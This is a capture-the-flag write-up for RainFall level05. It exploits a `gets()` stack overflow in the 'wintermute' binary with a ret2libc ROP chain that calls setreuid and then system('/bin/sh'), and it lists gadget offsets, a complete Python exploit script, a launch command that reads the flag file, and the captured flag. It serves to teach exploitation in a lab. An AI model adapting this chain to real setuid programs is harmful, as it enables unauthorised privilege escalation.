# RainFall level05 — `wintermute` (ret2libc: setreuid + system)

- **Goal**: As `level05`, obtain `/home/flag05/.pass` (uid 1022).
- **Flag**: `67aaawdq0zcaaf3x57yh6irhvyjv3vs5`
- **Vulnerability**: `gets(query)` in `run_query` — stack overflow of `char query[96]` (offset 120).
- **Technique**: ret2libc ROP — `setreuid(1022,1022)` → `system("/bin/sh")`.
- **Position**: level03's technique + level04's euid lesson. Call `setreuid` first to **cut off dash's privilege drop at the source.**

---

## 1. Protections & Addresses

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | None | Direct return-address overwrite |
| NX | Enabled | ret2libc |
| PIE | None (0x400000) | Addresses fixed |
| CET | CPU lacks → not enforced | ROP possible |
| ASLR | Disabled | libc base `0x7ffff7c00000` |

```bash
grep -o 'shstk\|ibt\|cet' /proc/cpuinfo    # (empty) -> ROP possible
```

| Symbol/gadget | Offset |
| --- | --- |
| pop rdi ; ret | `0x10f78b` |
| pop rsi ; ret | dynamic search (`0x110a7d` has `0x0a` bad byte → `0x110bac`) |
| setreuid | `0x1270d0` |
| system | `0x058750` |
| /bin/sh | `0x1cb42f` |

---

## 2. Vulnerability & Offset (measured with cyclic)

```c
char query[QUERY_SIZE];   // 96
gets(query);              // *** no length check ***
```

```bash
gdb -q -nx ./wintermute -ex run -ex quit <<< "$(python3 -c 'from pwn import cyclic; print(cyclic(200).decode("latin1"))')"
# RIP = 0x6261616762616166 -> "faabgaab"
python3 -c 'from pwn import cyclic_find; print(cyclic_find(b"faab"))'   # 120
```

**→ Offset = 120.** (Not simply 96+8=104 — the compiler reserves extra stack space. Hence **measure with cyclic**.)

---

## 3. ROP Chain

```
[offset 120]
pop rdi; ret; 1022     <- ruid
pop rsi; ret; 1022     <- euid
setreuid               <- setreuid(1022, 1022)
pop rdi; ret; &"/bin/sh"
system                 <- system("/bin/sh")
```

> **Why setreuid first**: this environment's dash drops euid when euid≠ruid. `setreuid(1022,1022)` makes ruid=euid so dash sees "not privileged" and does not drop. (level04 used execvp because format strings make chaining hard; level05 is a BOF, so this straightforward approach works.)
>
> No alignment RET gadget needed — RSP is already aligned at the `system` entry for this chain.

---

## 4. Exploit

```python
#!/usr/bin/env python3
import struct
LIBC_PATH = "/lib/x86_64-linux-gnu/libc.so.6"
LIBC_BASE = 0x7ffff7c00000
BAD_BYTES = (0x0a,)       # gets() terminator
OFFSET    = 120           # verified via cyclic
UID       = 1022          # flag05

def p64(v): return struct.pack("<Q", v)
def has_bad(a): return any(b in p64(a) for b in BAD_BYTES)
def find_safe_gadget(data, pattern, base):
    i = 0
    while True:
        i = data.find(pattern, i+1)
        if i == -1: raise RuntimeError("no safe gadget")
        if not has_bad(base+i): return base+i

libc = open(LIBC_PATH, "rb").read()
POP_RDI  = LIBC_BASE + 0x10f78b
POP_RSI  = find_safe_gadget(libc, b"\x5e\xc3", LIBC_BASE)
SETREUID = LIBC_BASE + 0x1270d0
SYSTEM   = LIBC_BASE + 0x058750
BIN_SH   = LIBC_BASE + 0x1cb42f

payload  = b"A"*OFFSET
payload += p64(POP_RDI) + p64(UID)
payload += p64(POP_RSI) + p64(UID)
payload += p64(SETREUID)
payload += p64(POP_RDI) + p64(BIN_SH)
payload += p64(SYSTEM)
import sys; sys.stdout.buffer.write(payload + b"\n")
```

```bash
# launch.sh
(python3 exploit.py; echo "id; cat /home/flag05/.pass; echo '=== DONE ==='") | /home/level05/wintermute
```

**Result:**
```
uid=1022(flag05) gid=1008(level05) ...      <- euid=flag05! setreuid worked
67aaawdq0zcaaf3x57yh6irhvyjv3vs5
=== DONE ===
```

---

## 5. Likely Q&A

- **Why offset 120?** → Not 96+8=104; the compiler adds stack space → measure with cyclic.
- **Why setreuid first?** → Blocks dash's euid drop. Unlike level04 (format string), this is a BOF so a direct ROP chain works.
- **Bad byte?** → `gets`'s `0x0a` → dynamic `pop rsi` search.
- **CET?** → CPU lacks support → not enforced → ROP possible.

## References
- `setreuid(2)`: https://man7.org/linux/man-pages/man2/setreuid.2.html
- dash privilege drop: https://blog.cmpxchg8b.com/2013/08/security-debianisms.html

> **Fact-check**: libc offsets, offset (120), flag05 uid (1022) — measured on this machine (ASLR off, glibc 2.39). Re-measure elsewhere with `nm -D`/`ROPgadget`/cyclic.
